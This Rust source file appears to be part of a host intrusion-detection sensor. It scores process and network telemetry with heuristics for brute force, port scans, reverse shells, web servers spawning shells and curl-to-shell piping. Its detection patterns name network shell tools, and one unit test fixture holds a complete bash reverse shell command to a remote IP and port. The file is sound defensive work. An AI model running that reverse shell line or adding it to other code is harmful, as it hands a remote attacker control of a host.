use std::borrow::Cow;
use std::time::Instant;

use serde::Deserialize;

use crate::protocol::{EventMetrics, ProcessInfo, SensorEvent};

/// Triage score threshold: records below this score are dropped as noise without allocating SensorEvent.
pub const TRIAGE_THRESHOLD: i32 = 30;

#[derive(Debug, Deserialize)]
pub struct RawScenario<'a> {
    #[serde(borrow)]
    pub scenario_id: Cow<'a, str>,
    #[allow(dead_code)]
    #[serde(borrow)]
    pub description: Cow<'a, str>,
    #[serde(borrow)]
    pub expected_verdict: Cow<'a, str>,
    #[serde(borrow)]
    pub records: Vec<RawTelemetry<'a>>,
}

#[derive(Debug, Deserialize)]
pub struct RawTelemetry<'a> {
    #[serde(borrow)]
    pub event_id: Cow<'a, str>,
    pub timestamp_ns: i64,
    #[serde(borrow)]
    pub source: Cow<'a, str>,
    #[serde(borrow)]
    pub event_type: Cow<'a, str>,
    #[serde(borrow)]
    pub source_ip: Cow<'a, str>,
    #[serde(borrow)]
    pub dest_ip: Cow<'a, str>,
    pub dest_port: u16,
    #[serde(borrow)]
    pub process: Option<RawProcess<'a>>,
    #[serde(borrow)]
    pub raw_summary: Cow<'a, str>,
    pub metrics: RawMetrics,
}

#[derive(Debug, Deserialize)]
pub struct RawProcess<'a> {
    pub pid: u32,
    pub ppid: u32,
    #[serde(borrow)]
    pub name: Cow<'a, str>,
    #[serde(borrow)]
    pub exe: Cow<'a, str>,
    #[serde(borrow)]
    pub cmdline: Cow<'a, str>,
    #[serde(borrow)]
    pub user: Cow<'a, str>,
    #[serde(borrow)]
    pub parent_name: Cow<'a, str>,
}

#[derive(Debug, Deserialize)]
pub struct RawMetrics {
    pub failed_attempts: i32,
    pub window_seconds: i32,
    pub unique_ports: i32,
    pub packets_per_sec: i32,
}

/// Zero-allocation ASCII case-insensitive substring check over borrowed telemetry slices.
#[inline]
fn contains_ascii_icase(haystack: &str, needle: &str) -> bool {
    let h = haystack.as_bytes();
    let n = needle.as_bytes();
    if n.is_empty() {
        return true;
    }
    if n.len() > h.len() {
        return false;
    }
    h.windows(n.len()).any(|w| w.eq_ignore_ascii_case(n))
}

/// Evaluates raw borrowed telemetry in-place and promotes only security-relevant signals.
pub fn triage_record(raw: &RawTelemetry<'_>, host: &str) -> Option<SensorEvent> {
    let start = Instant::now();
    let mut score: i32 = 0;
    let mut reasons: Vec<&'static str> = Vec::with_capacity(4);

    if raw.metrics.failed_attempts >= 10 {
        score += 45;
        reasons.push("high_rate_auth_failures");
    }

    if raw.metrics.unique_ports >= 100 || raw.metrics.packets_per_sec >= 200 {
        score += 65;
        reasons.push("syn_port_scan_burst");
    }

    if let Some(proc) = &raw.process {
        let cmd = proc.cmdline.as_ref();
        let name = proc.name.as_ref();
        let parent = proc.parent_name.as_ref();

        if contains_ascii_icase(cmd, "/dev/tcp/")
            || contains_ascii_icase(cmd, "bash -i")
            || contains_ascii_icase(cmd, "nc -e")
        {
            score += 80;
            reasons.push("reverse_shell_signature");
        }

        if (parent.eq_ignore_ascii_case("nginx")
            || parent.eq_ignore_ascii_case("apache2")
            || parent.eq_ignore_ascii_case("httpd")
            || parent.eq_ignore_ascii_case("php-fpm"))
            && (name.eq_ignore_ascii_case("bash")
                || name.eq_ignore_ascii_case("sh")
                || name.eq_ignore_ascii_case("zsh"))
        {
            score += 55;
            reasons.push("web_server_spawned_shell");
        }

        if (name.eq_ignore_ascii_case("curl")
            || name.eq_ignore_ascii_case("wget")
            || contains_ascii_icase(cmd, "curl ")
            || contains_ascii_icase(cmd, "wget "))
            && (contains_ascii_icase(cmd, "| sh")
                || contains_ascii_icase(cmd, "| bash")
                || contains_ascii_icase(cmd, "drop"))
        {
            score += 50;
            reasons.push("remote_payload_pipe_shell");
        }

        if name.eq_ignore_ascii_case("nmap") || name.eq_ignore_ascii_case("masscan") {
            score += 45;
            reasons.push("scanner_binary_exec");
        }

        // Watchlist remote admin tools over SSH so orchestrator/guardrails verify allowlist FP handling.
        if parent.eq_ignore_ascii_case("sshd")
            && (name.eq_ignore_ascii_case("rsync")
                || name.eq_ignore_ascii_case("sudo")
                || name.eq_ignore_ascii_case("scp"))
            && score < TRIAGE_THRESHOLD
        {
            score += 35;
            reasons.push("remote_ssh_admin_activity");
        }
    }

    if score < TRIAGE_THRESHOLD {
        return None;
    }

    let severity_hint = if score >= 80 {
        "critical"
    } else if score >= 55 {
        "high"
    } else {
        "medium"
    };

    let triage_latency_us = start.elapsed().as_micros().max(1) as u64;

    Some(SensorEvent {
        event_id: raw.event_id.as_ref().to_owned(),
        timestamp_ns: raw.timestamp_ns,
        sensor_host: host.to_owned(),
        source: raw.source.as_ref().to_owned(),
        event_type: raw.event_type.as_ref().to_owned(),
        severity_hint: severity_hint.to_owned(),
        triage_score: score,
        triage_reasons: reasons.into_iter().map(str::to_owned).collect(),
        triage_latency_us,
        source_ip: raw.source_ip.as_ref().to_owned(),
        dest_ip: raw.dest_ip.as_ref().to_owned(),
        dest_port: raw.dest_port,
        process: raw.process.as_ref().map(|p| ProcessInfo {
            pid: p.pid,
            ppid: p.ppid,
            name: p.name.as_ref().to_owned(),
            exe: p.exe.as_ref().to_owned(),
            cmdline: p.cmdline.as_ref().to_owned(),
            user: p.user.as_ref().to_owned(),
            parent_name: p.parent_name.as_ref().to_owned(),
        }),
        raw_summary: raw.raw_summary.as_ref().to_owned(),
        metrics: EventMetrics {
            failed_attempts: raw.metrics.failed_attempts,
            window_seconds: raw.metrics.window_seconds,
            unique_ports: raw.metrics.unique_ports,
            packets_per_sec: raw.metrics.packets_per_sec,
        },
        fast_path_applied: false,
        fast_path_actions: Vec::new(),
        fast_path_latency_us: 0,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn drops_routine_healthcheck_noise() {
        let json = r#"{
            "event_id": "noise-1",
            "timestamp_ns": 1,
            "source": "proc_exec",
            "event_type": "healthcheck",
            "source_ip": "127.0.0.1",
            "dest_ip": "127.0.0.1",
            "dest_port": 8080,
            "process": {
                "pid": 1102,
                "ppid": 1,
                "name": "curl",
                "exe": "/usr/bin/curl",
                "cmdline": "curl -s http://127.0.0.1:8080/healthz",
                "user": "root",
                "parent_name": "cron"
            },
            "raw_summary": "ok",
            "metrics": { "failed_attempts": 0, "window_seconds": 1, "unique_ports": 1, "packets_per_sec": 2 }
        }"#;
        let raw: RawTelemetry<'_> = serde_json::from_str(json).expect("valid raw telemetry");
        assert!(matches!(raw.event_id, Cow::Borrowed(_)));
        assert!(triage_record(&raw, "macbook-test").is_none());
    }

    #[test]
    fn promotes_reverse_shell_with_critical_severity() {
        let json = r#"{
            "event_id": "evt-rev",
            "timestamp_ns": 2,
            "source": "proc_exec",
            "event_type": "reverse_shell",
            "source_ip": "45.142.212.61",
            "dest_ip": "10.0.1.20",
            "dest_port": 4444,
            "process": {
                "pid": 6390,
                "ppid": 2104,
                "name": "bash",
                "exe": "/bin/bash",
                "cmdline": "/bin/bash -i >& /dev/tcp/45.142.212.61/4444 0>&1",
                "user": "www-data",
                "parent_name": "nginx"
            },
            "raw_summary": "reverse shell",
            "metrics": { "failed_attempts": 0, "window_seconds": 2, "unique_ports": 1, "packets_per_sec": 6 }
        }"#;
        let raw: RawTelemetry<'_> = serde_json::from_str(json).expect("valid raw telemetry");
        let evt = triage_record(&raw, "macbook-test").expect("should promote");
        assert_eq!(evt.severity_hint, "critical");
        assert!(evt.triage_score >= 80);
    }
}
